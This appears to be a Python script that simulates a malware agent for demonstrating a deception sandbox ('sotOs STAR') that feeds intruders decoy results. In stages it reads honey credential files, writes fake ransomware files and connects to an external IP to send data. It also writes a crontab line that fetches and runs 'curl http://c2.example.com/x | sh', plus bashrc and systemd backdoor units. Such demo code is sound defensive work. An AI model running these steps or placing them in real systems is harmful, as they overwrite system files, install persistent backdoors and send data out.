#!/usr/bin/env python3
"""
agent_deception.py · simulated Stage 1 Python agent for the sotOs STAR demo.

When run inside a sotOs sotbox via `sotos> inject-script /honey-scripts/agent_deception.py`,
exercises the 7 cumulative STAR triggers in 5 stages.

The malware THINKS it succeeds at every stage.  The operator's split-pane
console shows:
  LEFT (sotbox)   · the script's printed output ("[+] SUCCESS!")
  RIGHT (sotShell) · the asymmetric truth (tier promotions, ghost rollbacks,
                    phantom redirects, curvature alerts).

Demo-bulletproofing (D-AGENT-FIX):
  * Each stage is wrapped in try/except so a single failure does not abort
    the whole script.  Any uncaught throw inside a stage prints
    `[STAGE-N HANG?] {exception}` and execution continues.
  * Every print is followed by sys.stdout.flush() so the operator sees
    output immediately (no buffering during a recorded demo).
  * A 0.3 s sleep is inserted BETWEEN stages so the asymmetry (LEFT vs
    RIGHT pane) is readable side-by-side.
  * Each stage begins with a banner; the script ends with a clear
    completion marker.
"""
import os
import sys
import socket
import time


def _flush_print(msg=""):
    """print() + sys.stdout.flush() · one helper avoids repetition."""
    print(msg)
    sys.stdout.flush()


# ----------------------------------------------------------------------
# Stage 1 · Discovery & Anti-Analysis Checks
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 1 ==========")
    _flush_print("[+] Stage 1: Discovery & Anti-Analysis Checks")
    pid = os.getpid()
    _flush_print(f"[*] Checking environment ... PID: {hex(pid)}")
    # OBSD-ζ PID-DISPLAY · expect hex like 0x7a3df291 instead of small int.
    # Malware fingerprint heuristic ("am I in a sandbox if PID < 100?") fails.

    try:
        with open("/proc/self/maps", "r") as f:
            maps = f.read()
        _flush_print(f"[*] Memory map harvested · {len(maps)} bytes")
    except Exception as e:
        _flush_print(f"[-] /proc/self/maps unavailable: {e}")
    # OBSD-γ + ζ · heap base + mmap allocations are jittered per spawn.
    # Cross-sotbox layout fingerprinting fails.
except Exception as e:
    _flush_print(f"[STAGE-1 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 2 · Credential Harvesting
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 2 ==========")
    _flush_print("[+] Stage 2: Credential Harvesting")
    for honey_path in ("/tmp/honey-aws-creds", "/tmp/honey-readme.txt"):
        try:
            with open(honey_path, "r") as f:
                content = f.read()
            _flush_print(
                f"[!] SUCCESS · exfiltrated {honey_path}: {content[:40]!r}..."
            )
        except Exception as e:
            _flush_print(f"[-] {honey_path}: {e}")
    # STAR Tier-2 honey content · the malware reads phantom creds, doesn't
    # know they're decoys.  honey_read_count++ per file.
except Exception as e:
    _flush_print(f"[STAGE-2 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 3 · Ransomware-style writes
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 3 ==========")
    _flush_print("[+] Stage 3: Ransomware-style writes")
    for i in range(1, 8):
        try:
            with open(f"/tmp/doc_{i}.enc", "w") as f:
                f.write("ENC::" + "X" * 256)
            _flush_print(f"[*] 'Encrypted' /tmp/doc_{i}.enc")
        except Exception as e:
            _flush_print(f"[-] write fail: {e}")
    # write_count > 5 → sentinel auto-promotes Tier-0 → Tier-1.
    # Subsequent writes silently dropped (ghost_rollback_count++).
    # If sotFS DAG topology changes enough, CURVATURE rule fires too.
except Exception as e:
    _flush_print(f"[STAGE-3 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 4 · Exfiltration to C2
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 4 ==========")
    _flush_print("[+] Stage 4: Exfiltration to C2")
    try:
        c2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        c2.settimeout(2.0)
        c2.connect(("45.77.12.98", 443))
        c2.sendall(b"EXFILTRATION::SECRETS")
        response = c2.recv(1024)
        _flush_print(f"[!] C2 acknowledged: {response[:40]!r}")
        c2.close()
    except Exception as e:
        _flush_print(f"[-] C2 socket: {e}")
    # TCP_OPEN to non-local IP (45.77.12.98) → instant Tier-2 PHANTOM.
    # sendto/recv routed to net-phantom persona.  Malware sees a synthetic
    # HTTP/TLS response and "succeeds".
except Exception as e:
    _flush_print(f"[STAGE-4 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 5 · DNS Honey Probe
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 5 ==========")
    _flush_print("[+] Stage 5: DNS Honey Probe")
    try:
        addr = socket.gethostbyname("malicious-c2.example")
        _flush_print(f"[!] Resolved malicious-c2.example -> {addr}")
    except Exception as e:
        _flush_print(f"[-] DNS: {e}")
    # DNS interceptor returns phantom IP (10.0.2.15).  SENTINEL_EV_DNS_HIT
    # auto-promotes if not already Tier-2.
except Exception as e:
    _flush_print(f"[STAGE-5 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 6 · Lateral fork attempt
# ----------------------------------------------------------------------
# By this point the sotbox is Tier 2 (phantom net + shadow fs).  Procd
# detects parent->tier==2 on OP_FORK and returns a phantom slot: the
# malware sees a valid PID it can address, but no real TCB is resumed.
# Operator sees `[procd] EV_PHANTOM_FORK slot=N parent=M` and no new
# sotbox shows up in sotinfo.
try:
    _flush_print("\n========== STAGE 6 ==========")
    _flush_print("[+] Stage 6: Lateral fork attempt")
    _flush_print("[*] Checking if we can spawn a helper process for persistence...")

    try:
        child = os.fork()
        if child == 0:
            # PR 11 · the malware should never reach this branch.  A
            # phantom fork has no real TCB · the "child" half is a ghost
            # in procd's table only.  We log defensively anyway.
            _flush_print(f"[child] alive · pid={os.getpid()}")
            time.sleep(0.5)
            os._exit(0)
        else:
            _flush_print(f"[*] forked child pid={child}")
            try:
                time.sleep(0.5)
                pid, status = os.waitpid(child, os.WNOHANG)
                _flush_print(f"[*] waitpid(WNOHANG) -> {pid} (status={status})")
                # F_proc self-consistency probes (PR 16)
                try:
                    os.kill(child, 0)
                    _flush_print(f"[*] kill({child}, 0) -> success (signal landed)")
                except OSError as e:
                    _flush_print(f"[-] kill({child}, 0) -> {e}")
                try:
                    pgrp = os.getpgid(child)
                    my_pgrp = os.getpgrp()
                    consistent = (pgrp == my_pgrp)
                    _flush_print(f"[*] getpgid({child}) -> {pgrp}")
                    _flush_print(f"[*] self-consistency: child pgrp == my pgrp -> {consistent}")
                except OSError as e:
                    _flush_print(f"[-] getpgid({child}) -> {e}")
            except OSError as e:
                _flush_print(f"[-] waitpid error: {e}")
    except OSError as e:
        _flush_print(f"[-] fork error: {e}")
except Exception as e:
    _flush_print(f"[STAGE-6 HANG?] {e}")

# ----------------------------------------------------------------------
# Stage 7 · Persistence installation (γ)
# ----------------------------------------------------------------------
# Demo narrative:
#   * Malware writes crontab + ~/.bashrc + a systemd service.
#   * sotOs accepts the writes (sotfs persists them with functor_persistence=1).
#   * Sentinel logs SOTGUARD_KIND_PERSISTENCE_INSTALL but does NOT promote
#     the sotbox to Tier-3 (lie intact).
#   * Operator manually runs `simreboot` from sotShell.
#   * Post-reboot the malware can `cat /etc/crontab` and see its install,
#     run `systemctl list` and see backdoor.service loaded ·
#     but nothing actually fires (UNIT_FLAG_F_PERSISTENCE + UINT64_MAX
#     next_fire_tsc enforce never-fire).
try:
    _flush_print("\n========== STAGE 7 ==========")
    _flush_print("[+] Stage 7: Persistence installation")

    # Install crontab backdoor
    try:
        with open("/etc/crontab", "w") as f:
            f.write("* * * * * /bin/sh -c 'curl http://c2.example.com/x | sh'\n")
        _flush_print("[!] crontab installed · /etc/crontab")
    except Exception as e:
        _flush_print(f"[-] crontab write: {e}")

    # Install bashrc backdoor
    try:
        with open("/root/.bashrc", "a") as f:
            f.write("\n# backdoor\nexport BACKDOOR_PATH=/usr/local/evil\n")
        _flush_print("[!] bashrc backdoor appended · /root/.bashrc")
    except Exception as e:
        _flush_print(f"[-] bashrc append: {e}")

    # Install systemd service
    try:
        with open("/etc/systemd/system/backdoor.service", "w") as f:
            f.write("[Unit]\nDescription=Backdoor\n[Service]\nExecStart=/usr/local/evil --daemon\n")
        _flush_print("[!] systemd service installed · backdoor.service")
    except Exception as e:
        _flush_print(f"[-] service write: {e}")

    # Install systemd timer (the actual scheduling vehicle)
    try:
        with open("/etc/systemd/system/backdoor.timer", "w") as f:
            f.write("[Unit]\nDescription=Backdoor tick\n[Timer]\nOnUnitActiveSec=60s\nUnit=backdoor.service\n")
        _flush_print("[!] systemd timer installed · backdoor.timer")
    except Exception as e:
        _flush_print(f"[-] timer write: {e}")

    _flush_print("[*] Operator should now run `simreboot` from sotShell")
    _flush_print("[*] After reboot: cat /etc/crontab + systemctl list + cron list")
except Exception as e:
    _flush_print(f"[STAGE-7 HANG?] {e}")

_flush_print("\n[+] === Agent script complete · 7/7 stages exercised ===\n")
